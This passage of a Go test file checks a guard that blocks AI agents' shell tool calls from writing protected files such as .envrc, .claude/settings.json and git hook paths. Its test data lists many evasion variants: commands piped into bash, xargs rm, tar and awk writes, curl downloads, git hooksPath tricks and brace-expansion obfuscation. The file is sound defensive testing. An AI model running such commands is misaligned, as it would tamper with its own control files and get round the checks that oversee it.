			`tar -xf a.tar --to-command='cp x .envrc'`,
			`rsync a user@host:.envrc`,
			`rsync a rsync://host/.envrc`,
			`rsync a`,
			`tar -xf a.tar -O .envrc`,
			`yq '.a' .claude/settings.json`,
			`awk -i inplace '{print}' .envrc`,
			`awk --source '{print > ".envrc"}' input`,
			`awk -f script.awk .envrc`,
			`curl -o - https://e.test/.envrc`,
			`curl -O https://e.test/`,
			`git --git-dir .git config core.hooksPath x`,
			`git --exec-path /usr/lib/git-core config core.hooksPath x`,
			`git -cfoo=bar status`,
			`git -c alias.empty= status`,
			`git -c alias.bare status`,
			`git worktree`,
			`git worktree prune .envrc`,
			`git worktree move .envrc`,
			`git apply --directory=.claude p`,
			`git -C .claude apply p`,
			`git config --file .envrc set a b`,
			`git config edit`,
			`git config get a`,
			`git`,
			`history -w`,
			`unzip a.zip -x skip .envrc`,
			`sed -- -i .envrc`,
		} {
			t.Run("exercise/"+cmd, func(t *testing.T) {
				_ = extractCommandWriteTargets([]string{cmd}, false)
			})
		}
	})

	t.Run("gitTool edge cases and shellCommandStrings edge cases", func(t *testing.T) {
		// gitTool with parse error, compound stmt, and Assign word.
		if set := extractCommandWriteTargets([]string{`config "unclosed`}, true); !set.partial {
			t.Errorf("unclosed gitTool arg must mark partial: %+v", set)
		}
		set := extractCommandWriteTargets([]string{`-c`, `foo=bar`, `config`, `core.hooksPath`, `hooks`}, true)
		if !slices.Contains(set.definite, ".git/hooks") {
			t.Errorf("gitTool -c foo=bar + config core.hooksPath must record .git/hooks: %+v", set)
		}
		set = extractCommandWriteTargets([]string{`(cp payload .envrc)`}, true)
		if !slices.Contains(set.definite, ".envrc") {
			t.Errorf("gitTool compound stmt must still walk: %+v", set)
		}
		// shellCommandStrings edge cases: non-object, invalid JSON, non-string command.
		for _, raw := range []string{
			`["ls"]`,
			`{invalid`,
			`{"command": 123}`,
			`{"description": "only metadata"}`,
			`{"command": "ls", "extra": "x"}`,
		} {
			if _, ok := shellCommandStrings([]byte(raw)); ok {
				t.Errorf("shellCommandStrings(%s) should return false", raw)
			}
		}
	})
}

// TestCommandWriteTargetsBraceStepClamp covers brace sequences whose step is
// larger than the range. Bash yields only the start value, so each of these
// writes .envrc; a step that wrapped when narrowed to a rune once made the
// sequence unreadable instead of a definite protected target.
func TestCommandWriteTargetsBraceStepClamp(t *testing.T) {
	pc := credentialRelocationConfig(t)
	for _, cmd := range []string{
		`cp payload .{e..z..99999999999}nvrc`,
		`cp payload .{e..z..4294967296}nvrc`,
		`cp payload .{e..a..4294967296}nvrc`,
	} {
		t.Run(cmd, func(t *testing.T) { assertShellBlockedBy(t, pc, cmd, ruleAgentControlCmd) })
	}
}

// TestCommandWriteTargetsReceivingStdin checks which input a command reads
// when it is both piped into and redirected: bash connects the pipe first and
// then applies the command's own redirections, so a here-string, heredoc,
// file or descriptor on the receiving command replaces the pipe. A
// redirection inherited from an enclosing group does not.
func TestCommandWriteTargetsReceivingStdin(t *testing.T) {
	pc := credentialRelocationConfig(t)
	pc.IncompleteAction = config.ActionBlock
	for _, cmd := range []string{
		`printf 'true' | bash <<< 'echo x > .envrc'`,
		"printf 'true' | bash 0<<'EOF'\necho x > .envrc\nEOF",
		`{ printf 'echo x > .envrc' | bash; } <<< true`,
		`printf 'echo x > .envrc' | bash -s arg`,
		`printf 'echo x > .envrc' | bash /dev/stdin`,
		`xargs rm <<< .envrc`,
		`printf x | xargs rm <<< .envrc`,
		// A redirection from the command's own standard input keeps the pipe.
		`printf 'echo x > .envrc' | bash < /dev/stdin`,
		`printf 'echo x > .envrc' | bash < '/dev/fd/0'`,
		`printf 'echo x > .envrc' | bash 0<&0`,
		`printf .envrc | xargs rm < /dev/stdin`,
		`bash 0<&0 <<< 'echo x > .envrc'`,
		// A source the text cannot resolve may be the pipe: the pipe is
		// still read, and the unknown input is reported too.
		`printf 'echo x > .envrc' | bash < "$f"`,
		`printf .envrc | xargs rm < "$f"`,
	} {
		t.Run("definite/"+cmd, func(t *testing.T) { assertShellBlockedCommandRule(t, pc, cmd) })
	}
	for _, cmd := range []string{
		`printf 'echo x > .envrc' | bash < "$f"`,
		`printf .envrc | xargs rm < "$f"`,
	} {
		if set := extractCommandWriteTargets([]string{cmd}, false); !set.opaqueTargets {
			t.Errorf("%q: an unresolved stdin source must also report opaque targets: %+v", cmd, set)
		}
	}
	// Standard input from a file or descriptor the text does not show.
	for _, cmd := range []string{
		`printf 'echo x > .envrc' | bash < script.sh`,
		`printf 'echo x > .envrc' | bash 0<&3`,
		`printf 'echo x > .envrc' | bash 0>&3`,
		`bash < script.sh`,
		`{ bash; } < script.sh`,
		`printf .envrc | xargs rm < list`,
		`xargs rm < list`,
		// xargs input holding expansions: its words are not the text's words.
		`echo "$x" | xargs rm`,
		`echo * | xargs rm`,
		`xargs rm <<< "$x"`,
		"xargs rm <<EOF\n$(cat list)\nEOF",
		"cat <<EOF | xargs rm\n$x\nEOF",
	} {
		t.Run("incomplete/"+cmd, func(t *testing.T) { assertShellIncompleteCommandRule(t, pc, cmd) })
	}
	// The piped text never reaches the shell, or the input is only read.
	for _, cmd := range []string{
		`printf 'echo x > .envrc' | bash <<< true`,
		"printf 'echo x > .envrc' | bash <<'EOF'\ntrue\nEOF",
		`xargs grep pat < list`,
	} {
		t.Run("allowed/"+cmd, func(t *testing.T) { assertShellUnmatched(t, pc, cmd) })
	}
}

// TestCommandWriteTargetsKeyPassScope checks that the key pass of
// CheckToolCallJSON reads the same command strings as the value pass: prose
// in a known metadata field is not a command, while an unknown argument shape
// still reads every string.
func TestCommandWriteTargetsKeyPassScope(t *testing.T) {
	pc := credentialRelocationConfig(t)
	check := func(t *testing.T, args map[string]any) Verdict {
		t.Helper()
		raw, err := json.Marshal(args)
		if err != nil {
			t.Fatal(err)
		}
		values, truncated := ArgValues(raw)
		if truncated {
			t.Fatal("values truncated")
		}
		withKeys := extract.AllStringsFromJSON(raw)
		for k := range args {
			withKeys = append(withKeys, k)
		}
		return pc.CheckToolCallJSON("bash", values, withKeys, raw)
	}
	t.Run("description prose is not a command", func(t *testing.T) {
		v := check(t, map[string]any{"command": "git status", "description": "Check if echo x > .envrc is needed"})
		if v.Action == config.ActionBlock || slices.Contains(v.Rules, ruleAgentControlCmd) || slices.Contains(v.IncompleteRules, ruleAgentControlCmd) {
			t.Errorf("description text was read as a command: action=%q rules=%v incomplete=%v", v.Action, v.Rules, v.IncompleteRules)
		}
	})
	t.Run("command redirect still blocks", func(t *testing.T) {
		v := check(t, map[string]any{"command": "echo x > .envrc", "description": "set up the environment"})
		if v.Action != config.ActionBlock || !slices.Contains(v.Rules, ruleAgentControlCmd) {
			t.Errorf("action=%q rules=%v incomplete=%v (want block by %q)", v.Action, v.Rules, v.IncompleteRules, ruleAgentControlCmd)
		}
	})
	t.Run("unknown shape reads every string", func(t *testing.T) {
		v := check(t, map[string]any{"command": "git status", "note": "echo x > .envrc"})
		if v.Action != config.ActionBlock || !slices.Contains(v.Rules, ruleAgentControlCmd) {
			t.Errorf("action=%q rules=%v incomplete=%v (want block by %q)", v.Action, v.Rules, v.IncompleteRules, ruleAgentControlCmd)
		}
	})
}

// TestCommandWriteTargetsBraceStepExact pins brace sequence steps to bash's
// own expansion: numeric steps keep their real value (a clamp would change
// which names are written), steps near the integer limit stop at the end of
// the range, and letter steps larger than any letter range yield the start.
func TestCommandWriteTargetsBraceStepExact(t *testing.T) {
	for _, tc := range []struct {
		cmd  string
		want []string
	}{
		{`touch x{0..3000000000..2000000000}`, []string{"x0", "x2000000000"}},
		{`touch x{1..10..99999999999}`, []string{"x1"}},
		{`touch x{9223372036854775800..9223372036854775807..5}`, []string{"x9223372036854775800", "x9223372036854775805"}},
		{`touch x{9223372036854775806..9223372036854775807..99999999999}`, []string{"x9223372036854775806"}},
		{`touch x{a..z..4294967296}`, []string{"xa"}},
		{`touch x{a..z..9}`, []string{"xa", "xj", "xs"}},
	} {
		t.Run(tc.cmd, func(t *testing.T) {
			set := extractCommandWriteTargets([]string{tc.cmd}, false)
			if !slices.Equal(set.definite, tc.want) || set.opaqueTargets || set.partial {
				t.Errorf("definite=%v opaque=%v partial=%v, want definite=%v and a complete reading",
					set.definite, set.opaqueTargets, set.partial, tc.want)
			}
		})
	}
}
